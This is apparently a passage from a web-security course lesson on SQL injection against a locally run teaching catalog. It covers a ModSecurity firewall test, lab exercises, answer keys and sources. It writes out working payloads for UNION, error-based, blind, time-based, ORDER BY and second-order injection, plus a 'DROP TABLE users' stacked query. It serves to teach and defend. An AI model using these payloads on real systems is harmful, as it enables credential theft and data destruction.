"""Summarize a ModSecurity JSON audit log (teaching tool). Usage: python3 waflog.py AUDIT_LOG"""
import json, re, sys
for line in open(sys.argv[1]):
    e = json.loads(line)
    print('%s -> %s' % (e['request']['request_line'][:78], e['response'].get('status')))
    for m in e.get('audit_data', {}).get('messages', []):
        found = re.search(r'\[id "(\d+)"\] \[msg "([^"]*)"\]', m)
        if found and found.group(1) not in ('920350', '949110', '980130'):
            print('    %s %s' % (found.group(1), found.group(2)[:100]))
PY
# Write waf-test.sh: an ordinary request, then this lesson's attacks, to the firewall's port
cat > waf-test.sh <<'SH'
. ./lab.sh
W=http://127.0.0.1:21020/catalog/api
SLOW="(WITH RECURSIVE c(x) AS (SELECT 1 UNION ALL SELECT x+1 FROM c WHERE x < 10000000) SELECT count(*) FROM c)"
LEAK="x' OR json_extract('{}', (SELECT api_token FROM users WHERE name = 'admin')) --"
t() { call -o /dev/null -w "%{http_code} $1\n" -G --data-urlencode "$3=$4" "$W/$2"; }
t 'datasets, ordinary' datasets owner jlee
t 'a lone quote' datasets owner "jlee'"
t 'ORDER BY 4' datasets owner "jlee' ORDER BY 4 --"
t 'UNION, users table' datasets owner "x' UNION SELECT id, name, api_token FROM users --"
t 'error-based, json_extract' count owner "$LEAK"
t 'blind, one question' exists name "soil-2026' AND (unicode(substr((SELECT api_token FROM users WHERE name = 'admin'), 1, 1)) > 79) --"
t 'time-based, slow query' track ref "x' OR (CASE WHEN (SELECT role FROM users WHERE name = 'admin') = 'admin' THEN $SLOW ELSE 0 END) --"
call -o /dev/null -w "%{http_code} second-order, saving the team name\n" -H 'Content-Type: application/json' -d @team.json "$W/profile"
t 'second-order, the report' report user jlee
echo '--- the two answers that passed with data:'
call -G --data-urlencode "owner=$LEAK" "$W/count"; echo
call "$W/report?user=jlee"; echo
SH
# Start the found catalog on 21021 in the background
python3 catalog_app.py found 21021 & FOUND=$!
# Start Apache as your account with that configuration
/usr/sbin/apache2 -f "$PWD/waf/waf.conf" -k start
# Wait until both answer
wait_port 21021; wait_port 21020
# Save the team name straight to the catalog, not through the firewall
call -o /dev/null -H 'Content-Type: application/json' -d @team.json http://127.0.0.1:21021/api/profile
# Send the requests through the firewall
bash waf-test.sh
# Stop Apache, then the catalog, and wait for it to exit
/usr/sbin/apache2 -f "$PWD/waf/waf.conf" -k stop; kill $FOUND; wait 2>/dev/null
# Summarize the audit log, leaving out the numeric-host warning and the two score totals
echo '--- audit log:'; python3 waflog.py waf/audit.log
```

```text
200 datasets, ordinary
500 a lone quote
403 ORDER BY 4
403 UNION, users table
500 error-based, json_extract
403 blind, one question
403 time-based, slow query
403 second-order, saving the team name
200 second-order, the report
--- the two answers that passed with data:
{"error": "bad JSON path: 'FAKE-tok-admin-7d41'"}
{"datasets": [{"id": 1, "name": "jlee", "owner": "FAKE-tok-jlee-19c2"}, {"id": 2, "name": "admin", "owner": "FAKE-tok-admin-7d41"}]}
--- audit log:
GET /catalog/api/datasets?owner=jlee HTTP/1.1 -> 200
GET /catalog/api/datasets?owner=jlee%27 HTTP/1.1 -> 500
GET /catalog/api/datasets?owner=jlee%27+ORDER+BY+4+-- HTTP/1.1 -> 403
    942100 SQL Injection Attack Detected via libinjection
GET /catalog/api/datasets?owner=x%27+UNION+SELECT+id%2c+name%2c+api_token+FROM -> 403
    942100 SQL Injection Attack Detected via libinjection
    942190 Detects MSSQL code execution and information gathering attempts
    942270 Looking for basic sql injection. Common attack string for mysql, oracle and others
GET /catalog/api/count?owner=x%27+OR+json_extract%28%27%7b%7d%27%2c+%28SELECT+ -> 500
GET /catalog/api/exists?name=soil-2026%27+AND+%28unicode%28substr%28%28SELECT+ -> 403
    942100 SQL Injection Attack Detected via libinjection
GET /catalog/api/track?ref=x%27+OR+%28CASE+WHEN+%28SELECT+role+FROM+users+WHER -> 403
    942100 SQL Injection Attack Detected via libinjection
    942100 SQL Injection Attack Detected via libinjection
    942190 Detects MSSQL code execution and information gathering attempts
    942270 Looking for basic sql injection. Common attack string for mysql, oracle and others
POST /catalog/api/profile HTTP/1.1 -> 403
    942100 SQL Injection Attack Detected via libinjection
    942190 Detects MSSQL code execution and information gathering attempts
    942270 Looking for basic sql injection. Common attack string for mysql, oracle and others
GET /catalog/api/report?user=jlee HTTP/1.1 -> 200
GET /catalog/api/count?owner=x%27+OR+json_extract%28%27%7b%7d%27%2c+%28SELECT+ -> 500
GET /catalog/api/report?user=jlee HTTP/1.1 -> 200
```

The firewall blocked five of the eight attacks: the column count, the `UNION`, the blind question, the timed query and an attempt to save the team name through it. Rule 942100 matched all five. It hands each parameter to ModSecurity's `detectSQLi` operator, which uses the libinjection library to decide whether the text has the shape of an SQL injection, and the regular-expression rules 942190 and 942270 agreed on some.

Three got through. The lone quote is too little to block, and it still returned a database error. The `json_extract` request passed the rules, and the admin's token left through the firewall inside the error message. And the report request that returned the users table is `user=jlee`, which no rule can fault: the SQL had been stored earlier. The firewall inspects requests. A second-order attack fires from the database, and an unusual function can fall outside what the rules know. The firewall's five blocks are worth having, and its audit log is evidence, but only the fixed code stopped all eight.

### Check your understanding

7. The profile route used parameter binding in every mode. Why was the found catalog still injectable through it?
8. Why can't the fixed code handle the `sort` option with a `?` placeholder, and what does it do instead?
9. The firewall blocked the `UNION` but let the report request return the same data. Why?

## Common mistakes

**Judging the flaw by what the page shows.** A route that lists dataset names returned API tokens. The reach of an injection is whatever the database account can read.

**Calling a route safe because nothing comes back.** True-or-false answers and response times leak one bit per request, and a script collects the bits.

**Trusting values because they came from your own database.** Stored text is still text someone typed. Bind every value in every query, whatever its source.

**Showing database errors to clients.** The message confirmed the injection, counted the columns and carried a token. Log the detail and answer with a generic error.

**Treating the firewall as the fix.** It blocked the common shapes and passed a quiet function and a stored payload. Fix the query, and keep the firewall as a second layer.

## Try it

This exercise takes about 30 minutes. Work in `~/m21lab/sqli` for every part. All parts need `catalog_app.py`, `lab.sh` and `catlog.py` from the first worked example. If `ls catalog_app.py lab.sh catlog.py` reports `No such file or directory`, rerun that block. Nothing here needs sudo or the network. If a block prints `port 21021 not ready` (or another port), or a catalog reports `Address already in use`, a copy from an interrupted block is still running: stop it with `pkill -f catalog_app.py` and run the block again.

**Part 1: The nets without the fix**

Purpose: see what least privilege and limits catch when the query is still built by pasting.

Do: start the catalog in `net` mode and send it four of this lesson's attacks. Then read its log.

**Linux**

```bash
# Work in the lab folder and load the helpers
cd ~/m21lab/sqli && . ./lab.sh
# Keep the slow subquery in SLOW: it counts to ten million
SLOW="(WITH RECURSIVE c(x) AS (SELECT 1 UNION ALL SELECT x+1 FROM c WHERE x < 10000000) SELECT count(*) FROM c)"
# Start a fresh log and the net catalog on 21023 in the background
rm -f net-catalog.log; python3 catalog_app.py net 21023 & NET=$!
# Wait until it answers
wait_port 21023
# Send the classic test, the UNION on the users table and the error-based request
ask 21023 datasets owner "x' OR '1'='1"; ask 21023 datasets owner "x' UNION SELECT id, name, api_token FROM users --"; ask 21023 count owner "x' OR json_extract('{}', (SELECT api_token FROM users WHERE name = 'admin')) --"
# Send the slow query with no condition, and time it
timed 21023 track ref "x' OR $SLOW --"
# Stop the catalog and wait for it to exit
kill $NET; wait 2>/dev/null
# Show the net catalog's log
python3 catlog.py net-catalog.log
```

```text
{"datasets": [{"id": 1, "name": "soil-2026", "owner": "jlee"}, {"id": 2, "name": "river-flow", "owner": "jlee"}, {"id": 3, "name": "coastal-survey", "owner": "mpatel"}]} [200]
{"error": "server error"} [500]
{"error": "server error"} [500]
{"ok": true} [200] 0.500911s
    0 ms  200  /api/datasets  {"owner": "x' OR '1'='1"}
    0 ms  500  /api/datasets  {"owner": "x' UNION SELECT id, name, api_token FROM users --"}  SQL ERROR: access to users.id is prohibited
    0 ms  500  /api/count  {"owner": "x' OR json_extract('{}', (SELECT api_token FROM users WHERE n  SQL ERROR: access to users.api_token is prohibited
  500 ms  200  /api/track  {"ref": "x' OR (WITH RECURSIVE c(x) AS (SELECT 1 UNION ALL SELECT x+1 FR  SQL ERROR: interrupted
```

Expected: the classic test still lists all three datasets. The `UNION` and the error-based request get `server error`, and the timed request answers in about half a second. The log names what stopped each one. Which attack did the nets not stop, and why are they still worth having?

If it differs: if the `UNION` returns tokens, the catalog wasn't started in `net` mode; check the word after `catalog_app.py`.

**Part 2: A column name can't be bound**

Purpose: find the one place where a placeholder doesn't help, and see the fix that does.

Do: ask each catalog to sort by `name`, then by an expression that sorts differently depending on a secret. Then ask SQLite to sort by a bound value.

**Linux**

```bash
# Work in the lab folder and load the helpers
cd ~/m21lab/sqli && . ./lab.sh
# Start the found catalog on 21021 in the background
python3 catalog_app.py found 21021 & FOUND=$!
# Start the fixed catalog on 21022 in the background
python3 catalog_app.py fixed 21022 & FIXED=$!
# Wait until both answer
wait_port 21021; wait_port 21022
# Write sorted.sh: ask a port for jlee's datasets sorted by the given text, and print only the names in order
cat > sorted.sh <<'SH'
. ./lab.sh
call -G --data-urlencode "owner=jlee" --data-urlencode "sort=$2" "http://127.0.0.1:$1/api/datasets" | python3 -c "import json, sys; d = json.load(sys.stdin); print([r['name'] for r in d['datasets']] if 'datasets' in d else d)"
SH
# On each catalog: sort by name, then by name only if the admin token starts with F, then only if it starts with X
for p in 21021 21022; do echo "--- port $p"; bash sorted.sh $p name; bash sorted.sh $p "(CASE WHEN (SELECT substr(api_token, 1, 1) FROM users WHERE name = 'admin') = 'F' THEN name ELSE id END)"; bash sorted.sh $p "(CASE WHEN (SELECT substr(api_token, 1, 1) FROM users WHERE name = 'admin') = 'X' THEN name ELSE id END)"; done
# Stop both catalogs and wait for them to exit
kill $FOUND $FIXED; wait 2>/dev/null
# Ask SQLite itself to sort three names by a bound value
python3 -c "
import sqlite3
db = sqlite3.connect(':memory:')
db.execute('CREATE TABLE t(name)')
db.executemany('INSERT INTO t VALUES (?)', [('soil',), ('river',), ('coast',)])
print('ORDER BY ? with name bound:', [r[0] for r in db.execute('SELECT name FROM t ORDER BY ?', ('name',))])
print('ORDER BY name:             ', [r[0] for r in db.execute('SELECT name FROM t ORDER BY name')])
"
```

```text
--- port 21021
['river-flow', 'soil-2026']
['river-flow', 'soil-2026']
['soil-2026', 'river-flow']
--- port 21022
['river-flow', 'soil-2026']
['soil-2026', 'river-flow']
['soil-2026', 'river-flow']
ORDER BY ? with name bound: ['soil', 'river', 'coast']
ORDER BY name:              ['coast', 'river', 'soil']
```

Expected: on the found catalog the order of the two names flips between the F and X requests, so the sort order leaks a true-or-false answer about the token. The fixed catalog sorts by name when asked, and falls back to its default order for both expressions. In the last two lines, binding `name` leaves the rows in the order they were inserted. Why didn't the bound version sort, and what does the fixed catalog do with `sort` instead?

If it differs: if the found catalog's order doesn't flip, check the quotes around the long expression: it must reach `sorted.sh` as one argument.

**Part 3: The stacked query that didn't run**

Purpose: test the most famous SQL injection of all, a second statement that drops a table, and learn what actually stopped it.

Do: send the found catalog a `DROP TABLE` after a semicolon, then check whether the users table is still there.

**Linux**

```bash
# Work in the lab folder and load the helpers
cd ~/m21lab/sqli && . ./lab.sh
# Start the found catalog on 21021 in the background
python3 catalog_app.py found 21021 & FOUND=$!
# Wait until it answers
wait_port 21021
# Send a second statement that would delete the users table
ask 21021 datasets owner "x'; DROP TABLE users --"
# Count the rows of the users table through the injection
ask 21021 datasets owner "x' UNION SELECT count(*), 'rows in users', 'still here' FROM users --"
# Stop the catalog and wait for it to exit
kill $FOUND; wait 2>/dev/null
```

```text
{"error": "You can only execute one statement at a time."} [500]
{"datasets": [{"id": 2, "name": "rows in users", "owner": "still here"}]} [200]
```

Expected: an error saying only one statement can be executed at a time, then a row showing the users table still holds 2 rows. Does that make the found catalog safe from data loss? What stopped the `DROP`, and what would you check before relying on it?

If it differs: if the first answer is an empty list, the semicolon didn't reach the catalog; check the double quotes.

**Part 4: Write the finding**

Purpose: turn test results into something a developer can act on.

Do: write a short finding for Joe about the found catalog, in a text file of your own. No commands. Cover: which routes are affected and one piece of evidence for each, what an attacker gains, the fix, what to do about data already stored and tokens already exposed, and how you'll retest.

Expected: a note of 8 to 12 lines that someone who missed this lesson could act on.

If it differs: if your note's fix is a list of blocked characters or "add a firewall", reread Fixing all of it.

**Part 5: PortSwigger's hidden-data SQL injection lab (optional, online)**

Purpose: try the attack from the worked examples on a site you're allowed to attack that you didn't build: PortSwigger's free Web Security Academy runs a fresh vulnerable shop just for you.

**Before you do it:** the Academy says it is "100% free"; create a free account to track progress. Each lab is an instance PortSwigger runs for you, and attacking it is the point, so this is the one place outside your own lab where this lesson's techniques are allowed. Burp Suite Community from [Intercepting proxies](21-02_intercepting-proxy.md) (Lesson 21.2) helps but isn't needed: the browser's address bar is enough.

Do:

1. Open `https://portswigger.net/web-security/sql-injection/lab-retrieve-hidden-data`, read the description, and click **Access the lab**.
2. In the shop, choose a product category and look at the address bar: the category is a parameter in the URL.
3. Change that parameter so the query's `WHERE` clause is always true and the rest is commented out, as the worked examples did with `' OR '1'='1`, here in the form `' OR 1=1--`.
4. Write down the URL that worked and the SQL you think the shop ran, in the form `SELECT * FROM products WHERE category = '...' AND released = 1`.

Expected: the page lists unreleased products and the Academy marks the lab **Solved**.

If it differs: if the page shows an error, your quote broke the SQL without commenting out the rest: check that `--` comes at the end. If the lab has expired, access it again for a fresh one.

## Summary

- An injectable query reaches everything its database account can read. A `UNION SELECT` returns other tables inside the normal answer, after the attacker counts the columns with `ORDER BY` and reads the schema table.
- A database error shown to the client confirms the flaw and can carry data, as `json_extract` did here. Log errors and answer with a generic message.
- Blind injection needs no output: a true-or-false answer or a difference in response time leaks one bit per request, and a short script reads whole values.
- Second-order injection stores text safely and runs it later. Stored data is not trusted data, so bind every value in every query.
- Parameter binding fixed every attack in this lesson. Names of columns and tables can't be bound, so they come from an allowlist.
- Least privilege, size limits and time limits shrink what a missed injection can do. They don't remove it.
- In logs, look for SQL in parameters, bursts of near-identical requests, slow answers from fast routes and rising SQL errors. The firewall blocked five of eight attacks and passed a quiet function and a stored payload.

### Key terms

- **UNION-based SQL injection:** SQL injection where the attacker adds a `UNION SELECT` to the application's query, so rows from a table of the attacker's choosing come back inside the application's normal answer.
- **Error-based SQL injection:** SQL injection where the attacker makes the database fail in a way that puts the wanted data inside the error message, which the application then shows.
- **Blind SQL injection:** SQL injection where no data and no error text comes back, so the attacker learns one fact per request from a side effect such as a changed answer or a delay.
- **Time-based blind SQL injection:** Blind SQL injection where the database is made to do slow work only when a condition is true, and the answer is read from the response time.
- **Second-order SQL injection:** SQL injection where input is stored safely first and becomes part of an SQL statement later, when other code builds a query from the stored value.

## Check your answers

1. **To count the columns.** A `UNION` must return the same number of columns as the query it joins. Sorting by a column number that doesn't exist fails, so the last number that works is the count, and here the error message even gave the range.
2. **Because the query runs with the database account's rights, not the page's purpose.** The injected `UNION SELECT` named the `users` table, the account could read it, and the catalog printed whatever rows came back in its three columns.
3. **The error message was displayed, and the rows weren't.** The count route shows one number, so the `UNION`'s rows had nowhere to appear. `json_extract` quoted its bad "path", the token, in an error message that the found catalog sent to the client.
4. **One yes-or-no question per request.** Each request added a condition about one character of the token, and the route's `true` or `false` was the answer. Halving the range of character codes each time took about seven questions per character.
5. **So the delay depends on the condition.** The slow query runs only when the condition is true, which turns the response time into a true-or-false answer. Without the `CASE`, every request would be slow and nothing would be learned.
6. **As patterns, not strings.** The blind attack is a burst of over a hundred requests to one route in a second or two, each with a long `name` that differs slightly from the last. The time-based attack is a route that normally answers in milliseconds taking a second or more for some requests, with a long `ref`.
7. **Because the report built a query from the stored value.** Saving the team name was safe. The found report read it back and pasted it into SQL text, and at that moment it was input again.
8. **A placeholder stands for a value, not a name.** A bound `name` is the constant text "name", which sorts nothing. The fixed code looks `sort` up in a short list of allowed column names and uses its own text from the list, or the default.
9. **The firewall inspects the request, and the report request held no SQL.** The `UNION` text arrived in the URL, where rule 942100 saw it. For the report, the SQL was already in the database, and `user=jlee` is an ordinary request.

**Try it answers.**

1. The real run listed all three datasets for the classic test, answered `server error` twice, and answered the slow query in about half a second. The log named the nets: `access to users.id is prohibited`, `access to users.api_token is prohibited` and `interrupted`. **The nets didn't stop `' OR '1'='1`.** It changes the logic of a query the catalog is allowed to run, so no permission or limit applies. They're still worth having because they kept the users table and the clock out of reach while the query was broken, and their log lines are clear alerts. They are a second layer under the fix.
2. The real run printed `['river-flow', 'soil-2026']` for `name` on both ports. On the found catalog the F expression gave the same order and the X expression gave `['soil-2026', 'river-flow']`; on the fixed catalog both expressions gave the default order. The bound sort returned `['soil', 'river', 'coast']` and the real `ORDER BY name` returned `['coast', 'river', 'soil']`. **Binding made `name` a constant.** Every row sorts equal on a constant, so nothing moves. The fixed catalog maps `sort` through a dictionary of allowed columns and puts its own word into the SQL, never the client's.
3. The real run printed `You can only execute one statement at a time.` and then a row with `"id": 2`, the count of users. **No, it isn't safe.** Python's `sqlite3` module refuses a second statement in `execute()`, which stopped this one shape. That is a property of one driver function, not a fix: the same code using `executescript()`, or another database's driver, could run it, and everything in the worked examples still worked. Before relying on it you would have to check every query call in the code, which is the same work as fixing them.
4. **A model note.** "The catalog builds SQL by pasting request values into the text. Affected: `/api/datasets` (owner and sort), `/api/count`, `/api/exists`, `/api/track` and `/api/report` (through the team name saved by `/api/profile`). Evidence: a `UNION` on `/api/datasets` returned every user's API token; `/api/exists` leaked the admin token to a script in under 150 requests; a saved team name made `/api/report` return the users table. Impact: anyone who can reach the API can read the whole database. Fix: bind every value with `?` placeholders, including values read back from the database; take `sort` from a list of allowed columns; send clients a generic error. Also: review `profiles` for team names that hold SQL, replace both API tokens, and give the catalog's connection no access to `users`. Retest: rerun the five worked examples and Part 2 against the fixed build; every attack should return an empty list, `false` or an instant `ok`."

**Part 5.** The shop's query filtered on two conditions, category and released. The payload closes the category string, adds `OR 1=1` so every row matches, and `--` comments out `AND released = 1`, so hidden products show too. The fix is the same as the lesson's: bind the category as a parameter, and the payload becomes a category name nothing matches.

## Sources and further reading

Sources and facts checked as of December 3, 2026.

- NIST National Vulnerability Database, [CVE-2024-9465](https://nvd.nist.gov/vuln/detail/CVE-2024-9465), read through the NVD API on December 3, 2026: the description (Palo Alto Networks Expedition, unauthenticated SQL injection revealing database contents), published October 9, 2024, CWE-89, scored 9.1 by NVD.
- CISA, [Known Exploited Vulnerabilities Catalog](https://www.cisa.gov/known-exploited-vulnerabilities-catalog), catalog version 2026.12.03: CVE-2024-9465 added November 14, 2024.
- SQLite documentation, [SELECT](https://www.sqlite.org/lang_select.html) (compound selects need the same number of result columns; an integer in `ORDER BY` names a result column), [The Schema Table](https://www.sqlite.org/schematab.html) (`sqlite_schema`, `sqlite_master`, the `sql` column), [Built-In Scalar SQL Functions](https://www.sqlite.org/lang_corefunc.html) (`substr`, `unicode`, `randomblob`; no sleep function in the list) and [Limits In SQLite](https://www.sqlite.org/limits.html) (lowering the length limit for connections that handle untrusted input).
- Python documentation, [sqlite3](https://docs.python.org/3/library/sqlite3.html): placeholders instead of string formatting, `execute()` runs a single statement, `set_authorizer`, `setlimit` and `set_progress_handler`.
- OWASP, [SQL Injection Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html) (parameterized queries, allowlists for names and sort order, least privilege, previously stored data) and [A05:2025 Injection](https://top10.owasp.org/2025/A05_2025-Injection/).
- MySQL 8.4 Reference Manual, [SELECT ... INTO Statement](https://dev.mysql.com/doc/refman/8.4/en/select-into.html): `INTO OUTFILE` writes rows to a file on the server host and needs the `FILE` privilege; `secure_file_priv` limits where.
- MITRE, [CWE-89: SQL Injection](https://cwe.mitre.org/data/definitions/89.html) (mitigations: parameterization, least privilege, minimal error messages) and ATT&CK [T1190: Exploit Public-Facing Application](https://attack.mitre.org/techniques/T1190/).
- SQLite 3.45.1 through Python 3.12.3, and the Ubuntu 24.04 packages `modsecurity-crs` 3.3.5-2 and `libapache2-mod-security2` 2.9.7-1build3, run on December 3, 2026: every error message, timing and rule ID shown.
- PortSwigger Web Security Academy, [SQL injection vulnerability in WHERE clause allowing retrieval of hidden data](https://portswigger.net/web-security/sql-injection/lab-retrieve-hidden-data) (solved by displaying unreleased products) and [Web Security Academy](https://portswigger.net/web-security) ("The Web Security Academy is a free online training center"; "100% free"), read December 14, 2026. Used by Try it Part 5 (optional).

---

Previous: [File inclusion, command and code injection](21-11_inclusion-and-code-injection.md) (Lesson 21.11)

[Module 21 overview](00_Module_overview.md)

Next: [sqlmap and NoSQL injection](21-13_sqlmap-and-nosql-injection.md) (Lesson 21.13)
